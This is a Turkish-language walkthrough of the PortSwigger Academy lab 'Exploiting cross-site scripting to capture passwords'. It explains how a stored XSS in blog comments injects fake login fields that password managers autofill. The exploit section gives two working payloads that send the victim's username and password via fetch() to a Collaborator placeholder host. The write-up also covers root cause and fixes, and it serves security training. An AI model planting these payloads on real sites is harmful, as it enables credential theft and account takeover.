---
title: "Exploiting cross-site scripting to capture passwords"
short_title: "XSS · parola yakalama"
slug: xss-capture-passwords
order: 26
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, stored-xss, credential-theft, exploitation, owasp-a03]
description: "Blog yorum alanındaki stored XSS, tarayıcının parola yöneticisinin otomatik doldurduğu kimlik bilgilerini yakalamak ve kurbanın hesabını ele geçirmek için kullanılıyor."
tldr:
  vuln: "Yorum alanında stored XSS"
  impact: "Kurbanın parola yöneticisinden otomatik doldurulan kimlik bilgilerinin çalınması"
  root_cause: "Yorum içeriğine çıktı kodlaması uygulanmıyor"
  fix: "HTML çıktı kodlama, CSP, parola yöneticilerinde alan adı doğrulama"
---

## Senaryo

Blog uygulamasının yorum fonksiyonu stored XSS'e açık. Simüle edilmiş kurbanın tarayıcısında bir parola yöneticisi bulunuyor ve giriş bilgileri kayıtlı. Hedef, kurbanın kimlik bilgilerini yakalayıp hesabına erişmek.

## Keşif

Yorum alanı herhangi bir filtreleme olmadan HTML etiketlerini kabul ediyor. Önceki labda olduğu gibi stored XSS mevcut.

Bu sefer çerez yerine kimlik bilgilerini hedefliyoruz. Parola yöneticileri, aynı alan adında bir kullanıcı adı ve parola alanı gördüklerinde otomatik olarak bilgileri doldurur.

## Analiz

Parola yöneticileri şu koşullar sağlandığında otomatik doldurma yapar:

1. Sayfa, daha önce kimlik bilgilerinin kaydedildiği alan adında olmalı
2. `<input>` alanları `username` ve `password` türünde olmalı
3. Alanlar görünür veya gizli olabilir; çoğu parola yöneticisi bunu ayırt etmez

XSS ile sayfaya sahte giriş alanları enjekte edilirse, parola yöneticisi bunları otomatik doldurabilir. Ardından alanların değerleri okunup saldırganın sunucusuna gönderilebilir.

## İstismar

Yorum olarak aşağıdaki payload gönderilir:

```html
<input name=username id=username>
<input type=password name=password onchange="fetch('https://<BURP-COLLABORATOR-URL>', {
    method: 'POST',
    mode: 'no-cors',
    body: btoa(document.getElementById('username').value + ':' + this.value)
})">
```

Akış şu şekilde işler:

1. Kurban blog yazısını ziyaret eder
2. Sayfada `username` ve `password` alanları oluşur
3. Parola yöneticisi bu alanları tanır ve kayıtlı bilgilerle doldurur
4. Parola alanı doldurulunca `onchange` olayı tetiklenir
5. Script, kullanıcı adı ve parolayı Base64 kodlayarak saldırganın sunucusuna gönderir

Collaborator'da gelen isteğin gövdesini Base64'ten çözerek kimlik bilgilerini elde et:

```bash
echo "dXNlcm5hbWU6cGFzc3dvcmQ=" | base64 -d
# username:password
```

Bu bilgilerle giriş yapıldığında lab çözülür.

> **NOT** `onchange` olayı bazı parola yöneticilerinde tetiklenmeyebilir. Alternatif olarak bir `setTimeout` ile alanların değerlerini belirli aralıklarla kontrol eden bir yaklaşım kullanılabilir:
> ```html
> <script>
> setInterval(function(){
>   var u = document.getElementById('username');
>   var p = document.getElementById('password');
>   if(u.value && p.value) fetch('https://COLLABORATOR/', {method:'POST', mode:'no-cors', body: u.value+':'+p.value});
> }, 2000);
> </script>
> ```
{: .note }

## Kök neden

Stored XSS, saldırganın sayfanın DOM'unu tamamen kontrol etmesine olanak tanır. Sahte giriş alanları eklenerek parola yöneticisinin otomatik doldurma mekanizması istismar edilir. Parola yöneticisi, alanların meşru giriş formu mu yoksa XSS ile enjekte edilmiş mi olduğunu ayırt edemez.

## Düzeltme

- Yorum içeriğine **HTML çıktı kodlaması** uygulanarak XSS önlenmeli.
- **CSP** ile satır içi script'ler ve harici bağlantılara veri gönderimi engellenmeli.
- Parola yöneticileri, otomatik doldurma öncesinde formun bağlamını (form action, sayfa yapısı) daha dikkatli doğrulamalı.
- Kritik hesaplarda **çok faktörlü kimlik doğrulama** ek savunma katmanı sağlar.

## Çıkarımlar

- XSS ile yalnızca çerez değil, kimlik bilgileri de çalınabilir; bu durumda `HttpOnly` bayrağı koruma sağlamaz.
- Parola yöneticileri kullanıcı deneyimini iyileştirir ancak XSS bağlamında ek saldırı yüzeyi oluşturabilir.
- Bu saldırı, kurbanın kimlik bilgilerini **düz metin** olarak ele geçirir; çerez çalmaktan farklı olarak parola değiştirilerek kalıcı hesap devralma mümkün olur.
